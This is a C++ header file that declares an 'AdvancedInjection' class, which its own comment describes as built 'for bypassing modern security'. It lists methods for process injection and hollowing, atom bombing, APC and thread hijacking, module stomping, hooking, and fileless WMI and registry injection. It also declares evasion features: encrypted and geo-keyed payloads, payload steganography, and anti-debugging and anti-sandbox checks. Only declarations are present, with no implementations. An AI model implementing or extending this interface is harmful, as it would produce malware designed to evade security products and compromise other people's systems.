#ifndef ADVANCED_INJECTION_H
#define ADVANCED_INJECTION_H

#include "../utils/cross_platform.h"
#include <string>
#include <vector>
#include <memory>

// Advanced DLL injection techniques for bypassing modern security
class AdvancedInjection {
public:
    AdvancedInjection();
    ~AdvancedInjection();
    
    // Reflective DLL injection
    bool ReflectiveDLLInjection(DWORD processId, const std::vector<BYTE>& dllData);
    bool InjectReflectiveDLLFromMemory(DWORD processId, PVOID dllBase);
    
    // Process hollowing variations
    bool ProcessHollowingClassic(const std::string& targetPath, const std::string& payloadPath);
    bool ProcessHollowingTransacted(const std::string& targetPath, const std::vector<BYTE>& payload);
    bool ProcessDoppelganging(const std::string& targetPath, const std::vector<BYTE>& payload);
    bool ProcessHerpaderping(const std::string& targetPath, const std::vector<BYTE>& payload);
    
    // Atom bombing
    bool AtomBombing(DWORD processId, const std::vector<BYTE>& shellcode);
    bool GlobalAtomInjection(DWORD processId, const std::string& atomName, const std::vector<BYTE>& payload);
    
    // Thread execution hijacking
    bool ThreadExecutionHijacking(DWORD processId, const std::vector<BYTE>& shellcode);
    bool SuspendInjectResume(DWORD processId, const std::vector<BYTE>& shellcode);
    
    // Advanced APC techniques
    bool EarlyBirdAPC(const std::string& targetPath, const std::vector<BYTE>& shellcode);
    bool KernelAPC(DWORD processId, const std::vector<BYTE>& shellcode);
    bool SpecialUserAPC(DWORD processId, const std::vector<BYTE>& shellcode);
    
    // Memory mapping techniques
    bool SharedSectionInjection(DWORD processId, const std::vector<BYTE>& payload);
    bool ModuleStomping(DWORD processId, const std::string& targetModule, const std::vector<BYTE>& payload);
    bool DLLHollowing(DWORD processId, const std::string& legitimateDLL, const std::vector<BYTE>& payload);
    
    // Hooking-based injection
    bool InlineHookInjection(DWORD processId, const std::string& targetFunction, const std::vector<BYTE>& payload);
    bool IATHooking(DWORD processId, const std::string& moduleName, const std::string& functionName, PVOID hookFunction);
    bool VTableHooking(DWORD processId, PVOID objectInstance, DWORD methodIndex, PVOID hookFunction);
    
    // Advanced persistence
    bool PEHeaderInjection(DWORD processId, const std::vector<BYTE>& payload);
    bool TLSCallbackInjection(const std::string& targetPath, const std::vector<BYTE>& payload);
    bool EntryPointObfuscation(const std::string& targetPath);
    
    // Fileless techniques
    bool RegistryInjection(DWORD processId, const std::string& registryPath, const std::vector<BYTE>& payload);
    bool WMIEventInjection(const std::vector<BYTE>& payload);
    bool PowerShellReflectiveInjection(DWORD processId, const std::vector<BYTE>& payload);
    
    // Evasion techniques
    bool DelayedExecution(DWORD delayMs);
    bool EnvironmentKeyedPayload(const std::vector<BYTE>& encryptedPayload, const std::string& environmentKey);
    bool GeographicallyKeyedPayload(const std::vector<BYTE>& encryptedPayload);
    
private:
    // Helper structures
    struct ReflectiveDLLInfo {
        PVOID dllBase;
        DWORD dllSize;
        PVOID entryPoint;
        PVOID exportDirectory;
    };
    
    // PE manipulation
    bool ParsePEHeaders(const std::vector<BYTE>& peData, IMAGE_NT_HEADERS** ntHeaders, IMAGE_SECTION_HEADER** sections);
    bool RelocatePE(PVOID imageBase, PVOID newBase, const std::vector<BYTE>& peData);
    bool ResolveImports(PVOID imageBase, const std::vector<BYTE>& peData);
    PVOID GetProcAddressReflective(HMODULE hModule, const char* functionName);
    
    // Process manipulation
    bool CreateSuspendedProcess(const std::string& path, PROCESS_INFORMATION* pi);
    bool UnmapProcessImage(HANDLE hProcess, PVOID imageBase);
    bool AllocateImageMemory(HANDLE hProcess, PVOID preferredBase, SIZE_T imageSize, PVOID* allocatedBase);
    
    // Memory utilities
    bool WriteProcessMemorySafe(HANDLE hProcess, PVOID address, const void* data, SIZE_T size);
    bool ReadProcessMemorySafe(HANDLE hProcess, PVOID address, void* buffer, SIZE_T size);
    bool ProtectProcessMemory(HANDLE hProcess, PVOID address, SIZE_T size, DWORD protection);
    
    // Thread manipulation
    bool CreateRemoteThreadSafe(HANDLE hProcess, PVOID startAddress, PVOID parameter, HANDLE* hThread);
    bool HijackThread(HANDLE hThread, PVOID newEntryPoint);
    bool QueueAPCSafe(HANDLE hThread, PVOID apcRoutine, PVOID parameter);
    
    // Steganography
    std::vector<BYTE> HidePayloadInImage(const std::vector<BYTE>& payload, const std::vector<BYTE>& imageData);
    std::vector<BYTE> ExtractPayloadFromImage(const std::vector<BYTE>& imageData);
    
    // Encryption/Decryption
    std::vector<BYTE> EncryptPayload(const std::vector<BYTE>& payload, const std::string& key);
    std::vector<BYTE> DecryptPayload(const std::vector<BYTE>& encryptedPayload, const std::string& key);
    
    // Anti-analysis
    bool IsBeingDebugged();
    bool IsInSandbox();
    bool CheckSystemTime();
    bool ValidateEnvironment();
    
    // State management
    std::vector<HANDLE> m_injectedProcesses;
    std::vector<HANDLE> m_createdThreads;
};

// Reflective DLL loader structures
typedef struct _REFLECTIVE_DLL_INFO {
    HMODULE hModule;
    PVOID EntryPoint;
    DWORD ImageSize;
} REFLECTIVE_DLL_INFO, *PREFLECTIVE_DLL_INFO;

// Custom PE loader
class PELoader {
public:
    static bool LoadPEFromMemory(const std::vector<BYTE>& peData, PVOID baseAddress, HMODULE* hModule);
    static bool UnloadPE(HMODULE hModule);
    static PVOID GetExportAddress(HMODULE hModule, const char* exportName);
    
private:
    static bool ProcessRelocations(PVOID imageBase, PVOID newBase, const std::vector<BYTE>& peData);
    static bool ProcessImports(PVOID imageBase, const std::vector<BYTE>& peData);
    static bool MapSections(PVOID imageBase, const std::vector<BYTE>& peData);
};

#endif // ADVANCED_INJECTION_H
